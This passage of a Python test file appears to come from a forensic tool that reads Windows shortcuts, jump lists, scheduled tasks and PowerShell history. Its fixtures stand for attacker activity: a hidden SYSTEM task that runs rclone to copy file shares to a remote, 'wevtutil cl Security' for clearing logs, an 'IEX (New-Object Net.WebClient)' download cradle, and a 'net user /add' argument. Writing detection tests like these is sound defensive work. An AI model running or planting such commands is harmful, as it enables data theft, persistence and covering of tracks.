        self.assertEqual({k: f[k] for k in ("Task", "Runs", "Arguments", "Trigger", "Runs as", "Author", "Made", "Hidden", "Turned on")},
                         {"Task": "\\Updater", "Runs": "C:\\Users\\Public\\rclone.exe", "Arguments": "copy D:\\Shares remote:backup", "Trigger": "When anyone signs in", "Runs as": "SYSTEM, with the highest rights it has",
                          "Author": "FS01\\j.example", "Made": "2026-03-12 23:40:00", "Hidden": "Yes", "Turned on": "Yes"})
        self.assertIn("highest rights", f["Run level"])
        self.assertEqual([b["at"] for b in got["branches"]], ["xml"])
        file = self.l["taskFile"]
        self.assertEqual([c["at"] for c in file["crumbs"]], ["", "xml"])
        self.assertTrue(file["text"].startswith("<?xml") and file["text"].endswith("</Task>"))
        self.assertIn("      <Command>C:\\Users\\Public\\rclone.exe</Command>\n", file["text"])
        self.assertEqual(self.fields(self.l["taskFind"]), {"Runs": "C:\\Users\\Public\\rclone.exe"})
        # Written on one line, it is given a line for each element.
        self.assertIn("\n  <Actions>\n    <ComHandler>\n      <ClassId>", self.l["taskOneLine"]["text"])
        # What read() no longer says of each of Windows' own tasks is still said of one that is opened.
        self.assertEqual(self.l["taskHandler"]["notes"], ["This task starts a part of Windows by its class id ({11111111-2222-3333-4444-555555555555}), not a program.", UNDATED])
        self.assertEqual(self.fields(self.l["taskHandler"])["Starts a part of Windows"], "{11111111-2222-3333-4444-555555555555}")
        many = self.fields(self.l["secretTask"])
        self.assertEqual((many["Runs 1"], many["Runs 2"], many["Decoded 3"]), ("C:\\Tools\\sync.exe", "net.exe", "IEX (New-Object Net.WebClient)"))

    def test_history_opens_as_a_row_for_each_line(self):
        got = self.l["history"]
        self.assertEqual([c["label"] for c in got["columns"]], ["Line", "Command", "Why it is marked"])
        self.assertEqual((got["total"], got["rows"][0]["cells"], got["rows"][-1]["cells"]), (8, [9, "wevtutil cl Security", "Clears an event log"], [1, "whoami", ""]))
        self.assertEqual([(f["label"], [(o["label"], o["n"]) for o in f["options"]]) for f in got["filters"]], [("Marked", [("Marked", 3), ("Not marked", 5)])])
        self.assertEqual([r["cells"][0] for r in self.l["historyMarked"]["rows"]], [9, 6, 5])
        self.assertEqual(self.l["historyMarked"]["rows"][1]["more"], [{"label": "Decoded", "value": "IEX (New-Object Net.WebClient)", "type": "code"}])
        self.assertEqual([r["cells"][0] for r in self.l["historyFind"]["rows"]], [3])
        self.assertEqual(self.l["historyOldest"], [1, "whoami", ""])
        self.assertEqual(self.l["historyEmpty"]["notes"], ["The history is empty."])

    def test_no_password_key_or_token_comes_back(self):
        self.assertEqual(self.l["leaks"], [])
        shown = {r["cells"][0]: r["cells"][1] for r in self.l["history"]["rows"]}
        self.assertEqual((shown[3], shown[4]), ("net use Z: \\\\FS01\\Finance /user:svc (hidden)", "$p = ConvertTo-SecureString '(hidden)' -AsPlainText -Force"))
        self.assertEqual((shown[5], shown[7], shown[8]), ("curl.exe -H 'Authorization: Bearer (hidden)' https://files.example/a", ".\\tool.exe --api-key (hidden) /p:(hidden)", "Get-Help about_Passwords"))
        self.assertEqual(self.l["historyFindSecret"], 0)  # nor can one be found by searching for it
        self.assertEqual(self.l["secretTaskRead"]["task"]["command"], "C:\\Tools\\sync.exe --user svc --password (hidden) --quiet")
        self.assertIn("<Arguments>user helper (hidden) /add</Arguments>", self.l["secretTaskFile"]["text"])

    def test_every_view_keeps_to_the_contract(self):
        views = {name: v for name, v in self.l.items() if isinstance(v, dict) and "title" in v}
        self.assertGreater(len(views), 20)
        for name, v in views.items():
            self.assertRegex(v["title"], r"^[A-Z]", name)
            for note in v["notes"]:
                self.assertRegex(note, r"^[A-Z].*\.$", name)
            if "text" in v:
                continue
            for c in v["columns"]:
                self.assertIn(c["type"], ("text", "time", "size", "number", "path", "code"), name)
            for row in v["rows"]:
                self.assertEqual(len(row["cells"]), len(v["columns"]), name)
                for cell in row["cells"]:
                    self.assertLessEqual(len(str(cell)), 300, name)
                for m in row["more"]:
                    self.assertTrue(m["label"] and m["value"], (name, m))
            for f in v["filters"]:
                self.assertTrue(1 < len(f["options"]) <= 60, name)
        self.assertEqual(self.l["nulls"], [None, None, None])

    # Everything

    def test_other_files_are_not_read(self):
        self.assertEqual(set(self.c["nulls"]), {"empty", "textFile", "wrongLnk", "wrongJump", "otherXml", "notXml", "png", "historyOfSomethingElse", "binaryHistory"})
        for name, got in self.c["nulls"].items():
            self.assertIsNone(got, name)

    def test_what_a_person_reads_fits_the_page(self):
        kinds, titles, by = set(), set(), set()
        for name, got in self.c.items():
            if name == "nulls":
                continue
            self.assertRegex(got["what"], r"^[A-Z].*[^.]$", name)
            for note in got.get("notes", []):
                self.assertRegex(note, r"^[A-Z].*\.$", name)
            for e in got["events"] if isinstance(got.get("events"), list) else []:
                kinds.add(e["kind"])
            for l in got.get("lists", []):
                titles.add(l["title"])
                rows = l.get("rows", l.get("first", []))
                self.assertLessEqual(len(l.get("rows", [])), 200, name)
                for row in rows:
                    self.assertLessEqual(len(row["text"]), 500, name)
                    self.assertLessEqual(len(row["note"]), 120, name)
            for p in got.get("programs", []):
                by.add(p["by"])
        self.assertEqual(kinds, {"opened", "shortcut", "task"})
        self.assertEqual(by, {"task"})
        self.assertEqual(titles, {"Recent files, from shortcuts", "Shortcuts", "Recent files, from jump lists", "Jump list items a program set", "PowerShell commands typed",
                                  "Older PowerShell commands worth a look"})

    def test_a_damaged_file_never_hangs_or_crashes(self):
        got = node("damaged")
        self.assertEqual(got["otherErrors"], [])
        self.assertEqual(got["reads"], got["results"] + got["nulls"] + got["plainErrors"])
        self.assertGreater(got["reads"], 20000)
        self.assertGreater(got["results"], 1000)
        self.assertGreater(got["plainErrors"], 100)
        # Whatever is read also opens, and a jump list that cannot be read opens with the reason in its notes.
        self.assertEqual((got["opened"], got["openErrors"], got["differ"]), (got["results"] + got["plainErrors"], 0, 0))
        self.assertLess(got["slowest"], 5000, "one damaged file took this many milliseconds")


class Fixtures(unittest.TestCase):
    """tests/data/links: what the maker writes today, and nothing of the machine it was written on."""

    def test_the_fixtures_are_what_the_maker_writes(self):
        got = node("fixtures")
        if got is None:
            self.skipTest("Node 20 or newer is not installed")
        self.assertEqual(set(got), set(KEPT))
        for name, file in got.items():
            self.assertTrue(file["same"], f"{name} is not what the maker writes now: python tests/test_evidence_links.py --write-fixtures")
            self.assertTrue(file["again"], f"{name}: the maker wrote two different files from the same words")

    def test_the_folder_holds_only_those(self):
        self.assertEqual(sorted(p.name for p in FIXTURES.iterdir()), sorted(KEPT))

    def test_no_fixture_names_this_machine_or_its_account(self):
        names = {socket.gethostname(), getpass.getuser(), os.environ.get("COMPUTERNAME", ""), os.environ.get("USERNAME", "")} - {""}
        for name in KEPT:
            data = (FIXTURES / name).read_bytes()
            # As one-byte text and as two-byte text from either byte, and as a whole word: "user" is not in "Users".
            texts = [data.decode("latin-1").lower(), data.decode("utf-16-le", "ignore").lower(), data[1:].decode("utf-16-le", "ignore").lower()]
            for mine in names:
                word = re.compile(r"(?<![a-z0-9])" + re.escape(mine.lower()) + r"(?![a-z0-9])")
                self.assertFalse(any(word.search(text) for text in texts), f"{name} holds the name of this machine or this account")

    def test_the_task_is_xml_with_the_names_of_microsofts_schema(self):
        data = (FIXTURES / "Updater").read_bytes()
        self.assertEqual(data[:2], b"\xff\xfe")
        self.assertIn("\r\n", data.decode("utf-16"))
        root = ET.fromstring(data)  # the maker's own file, checked above to be just what it writes
        self.assertEqual(root.tag, "{%s}Task" % SCHEMA)
        self.assertEqual([child.tag.split("}")[1] for child in root], ["RegistrationInfo", "Triggers", "Principals", "Settings", "Actions"])
        for element in root.iter():
            space, _, name = element.tag[1:].partition("}")
            self.assertEqual(space, SCHEMA)
            self.assertIn(name, TASK_NAMES)
        find = lambda path: root.findtext("/".join("{%s}%s" % (SCHEMA, part) for part in path.split("/")))
        self.assertEqual((find("Actions/Exec/Command"), find("Actions/Exec/Arguments")), ("C:\\Users\\Public\\rclone.exe", "copy D:\\Shares remote:backup"))
        self.assertEqual((find("RegistrationInfo/Date"), find("RegistrationInfo/Author"), find("RegistrationInfo/URI")), ("2026-03-12T23:40:00", "FS01\\j.example", "\\Updater"))
        self.assertEqual((find("Principals/Principal/UserId"), find("Settings/Hidden")), ("S-1-5-18", "true"))


@unittest.skipUnless(sys.platform == "win32", "needs Windows")
class Windows(unittest.TestCase):
    """The maker's files in Windows' own readers, and Windows' own files in the reader."""

    @classmethod
    def setUpClass(cls):
        cls.folder = tempfile.mkdtemp(prefix="trawl-links-")
        cls.addClassCleanup(shutil.rmtree, cls.folder, ignore_errors=True)
        cls.wrote = node("write", cls.folder)
        if cls.wrote is None:
            raise unittest.SkipTest("Node 20 or newer is not installed")

    def read(self, file, name, folder=RECENT, created=0, modified=T):
        return node("read", os.path.join(self.folder, file), name, folder, str(created), str(modified))

    def test_the_shell_opens_every_shortcut_the_maker_writes(self):
        got = powershell(
            "$shell = New-Object -ComObject WScript.Shell; $out = @{}; "
            "foreach ($f in Get-ChildItem -LiteralPath $env:TRAWL_FOLDER -Filter *.lnk) { $s = $shell.CreateShortcut($f.FullName); "
            "$out[$f.Name] = @{ target = $s.TargetPath; args = $s.Arguments; dir = $s.WorkingDirectory; name = $s.Description; icon = $s.IconLocation; style = $s.WindowStyle } }", self.folder)
        if got is None:
            self.skipTest("The Windows shell could not be asked")
        self.assertEqual(len(self.wrote["shortcuts"]), 8)
        for name, want in self.wrote["shortcuts"].items():
            self.assertEqual(got.get(name), want, name)

    def test_the_reader_reads_shortcuts_the_shell_writes(self):
        target = os.path.join(self.folder, "target file.txt")
        with open(target, "wb") as f:
            f.write(b"x" * 1234)
        got = powershell(
            "$shell = New-Object -ComObject WScript.Shell; "
            "$a = $shell.CreateShortcut($env:TRAWL_FOLDER + '\\windows-a.lnk'); $a.TargetPath = 'Q:\\Made Up Folder\\report final.docx'; $a.Arguments = '--flag one'; $a.Description = 'A made-up shortcut'; $a.Save(); "
            "$b = $shell.CreateShortcut($env:TRAWL_FOLDER + '\\windows-b.lnk'); $b.TargetPath = $env:TRAWL_FOLDER + '\\target file.txt'; $b.Arguments = '/x'; $b.Save(); "
            "$out = @{ done = $true }", self.folder)
        if got is None:
            self.skipTest("The Windows shell could not be asked")
        (a,) = self.read("windows-a.lnk", "report final.docx.lnk")["events"]
        self.assertEqual((a["kind"], a["what"], a["t"], a["path"]), ("opened", "Opened", T, "Q:\\Made Up Folder\\report final.docx"))
        self.assertEqual(a["detail"], "Arguments: --flag one")
        (b,) = self.read("windows-b.lnk", "target file.txt.lnk")["events"]
        # This one names this machine and this account's folder, so what failed is said without them.
        self.assertTrue(os.path.exists(b["path"]) and os.path.samefile(b["path"], target), "the target of a shortcut Windows wrote was not read back")
        self.assertIn(", 1,234 bytes", b["detail"])
        self.assertIn("arguments: /x", b["detail"])
        with open(os.path.join(self.folder, "windows-b.lnk"), "rb") as f:
            tracked = b"\x60\x00\x00\x00\x03\x00\x00\xa0" in f.read()
        machine = re.search(r"on the machine ([^;]+)", b["detail"])
        self.assertEqual(bool(machine), tracked, "whether the shortcut names its machine was read wrongly")
        if machine:
            self.assertTrue(machine.group(1).lower() == os.environ.get("COMPUTERNAME", "").lower()[:15], "the machine a shortcut Windows wrote names was not read back")
        self.assertRegex(b["detail"], r"[Dd]rive serial [0-9A-F]{4}-[0-9A-F]{4}|label [^,]+, serial [0-9A-F]{4}-[0-9A-F]{4}")

    def test_windows_opens_every_jump_list_and_the_reader_reads_what_windows_writes(self):
        try:
            storage = Storage()
        except OSError:
            self.skipTest("Windows' compound-file code could not be loaded")
        self.assertEqual(len(self.wrote["jumps"]), 4)
        for name, want in self.wrote["jumps"].items():
            streams = storage.streams(os.path.join(self.folder, name))
            numbered = ["%x" % (i + 1) for i in range(len(want["paths"]))]
            self.assertEqual(sorted(streams), sorted(["DestList"] + numbered), name)
            self.assertEqual(int.from_bytes(streams["DestList"][:4], "little"), want["version"], name)
            self.assertEqual(int.from_bytes(streams["DestList"][4:8], "little"), len(want["paths"]), name)
            for n in numbered:
                self.assertEqual(streams[n][:20].hex(), "4c0000000114020000000000c000000000000046", name)
            mine = self.read(name, name, HOME + "\\AppData\\Roaming\\Microsoft\\Windows\\Recent\\AutomaticDestinations")
            self.assertEqual([e["path"] for e in mine["events"]], want["paths"], name)
            for sector in (512, 4096):
                rebuilt = f"windows-{sector}-{name}"
                storage.write(os.path.join(self.folder, rebuilt), {"DestList": streams["DestList"], **{n: streams[n] for n in numbered}}, sector)
                with open(os.path.join(self.folder, rebuilt), "rb") as f:
                    self.assertEqual(int.from_bytes(f.read(32)[30:32], "little"), 9 if sector == 512 else 12)
                theirs = self.read(rebuilt, name, HOME + "\\AppData\\Roaming\\Microsoft\\Windows\\Recent\\AutomaticDestinations")
                self.assertEqual(theirs, mine, f"{name}, as Windows writes it with sectors of {sector} bytes")

    def test_task_scheduler_reads_every_task_the_maker_writes(self):
        got = powershell(
            "$service = New-Object -ComObject Schedule.Service; $service.Connect(); $out = @{}; "
            "foreach ($f in Get-ChildItem -LiteralPath $env:TRAWL_FOLDER -Filter *.task) { $t = $service.NewTask(0); $t.XmlText = [IO.File]::ReadAllText($f.FullName); "
            "$x = [xml][IO.File]::ReadAllText($f.FullName); $n = $t.Triggers.Count; $every = ''; $type = 0; if ($n) { $type = $t.Triggers.Item(1).Type; $every = [string]$t.Triggers.Item(1).Repetition.Interval }; "
            "$out[$f.Name] = @{ root = $x.DocumentElement.LocalName; space = $x.DocumentElement.NamespaceURI; author = [string]$t.RegistrationInfo.Author; date = [string]$t.RegistrationInfo.Date; "
            "actions = $t.Actions.Count; kind = $t.Actions.Item(1).Type; command = $t.Actions.Item(1).Path; args = [string]$t.Actions.Item(1).Arguments; user = [string]$t.Principal.UserId; "
            "level = $t.Principal.RunLevel; hidden = $t.Settings.Hidden; enabled = $t.Settings.Enabled; triggers = $n; type = $type; every = $every } }", self.folder)
        if got is None:
            self.skipTest("Task Scheduler could not be asked")
        self.assertEqual(sorted(got), sorted(self.wrote["tasks"]))
        self.assertEqual(len(got), 5)
        accounts = {"SYSTEM": ("S-1-5-18", "SYSTEM"), "NETWORK SERVICE": ("S-1-5-20", "NETWORK SERVICE"), "LOCAL SERVICE": ("S-1-5-19", "LOCAL SERVICE")}
        for name, want in self.wrote["tasks"].items():
            task = got[name]
            self.assertEqual((task["root"], task["space"]), ("Task", SCHEMA), name)
            self.assertEqual((task["actions"], task["kind"], task["command"], task["args"]), (1, 0, want["command"], want["args"]), name)
            self.assertEqual((task["author"], task["date"], task["hidden"], task["enabled"]), (want["author"], want["date"], want["hidden"], True), name)
            self.assertIn(task["user"], accounts.get(want["runAs"], (want["runAs"],)), name)
            self.assertEqual(task["level"], 1 if want["runAs"] in accounts else 0, name)
            self.assertEqual((task["triggers"], task["type"]), (want["triggers"], want["type"]), name)
        self.assertEqual(got["Sync.task"]["every"], "PT15M")


if __name__ == "__main__":
    if "--write-fixtures" in sys.argv:
        wrote = node("fixtures", "write")
        if wrote is None:
            sys.exit("Node 20 or newer is not installed.")
        print("\n".join(f"{name}: {file['bytes']:,} bytes" for name, file in wrote.items()))
    else:
        unittest.main()
